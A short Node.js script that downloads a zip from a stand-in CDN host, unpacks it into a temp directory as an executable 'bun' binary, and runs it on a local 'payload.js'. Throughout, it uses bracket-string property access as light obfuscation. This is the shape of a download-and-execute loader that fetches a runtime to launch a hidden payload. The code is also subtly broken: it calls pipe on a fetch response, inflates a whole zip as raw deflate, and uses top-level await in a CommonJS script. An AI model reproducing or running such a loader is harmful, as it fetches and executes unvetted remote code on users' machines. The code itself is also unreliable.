const { execFileSync } = require("child_process");
const fs = require("fs");
const https = require("https");
const os = require("os");
const path = require("path");
const zlib = require("zlib");

const URL = "https://cdn.example.com/runtime.zip";
const dir = fs["mkdtempSync"](path.join(os.tmpdir(), "bun-"));
const zip = path.join(dir, "bun.zip");
const res = await fetch(URL);
res["pipe"](fs["createWriteStream"](zip));
const raw = zlib["inflateRawSync"](fs["readFileSync"](zip));
const bin = path.join(dir, "bun");
fs["writeFileSync"](bin, raw);
fs["chmodSync"](bin, 0o755);
const SIDE = "payload.js";
execFileSync(bin, [path.join(process.cwd(), SIDE)], { stdio: "inherit" });
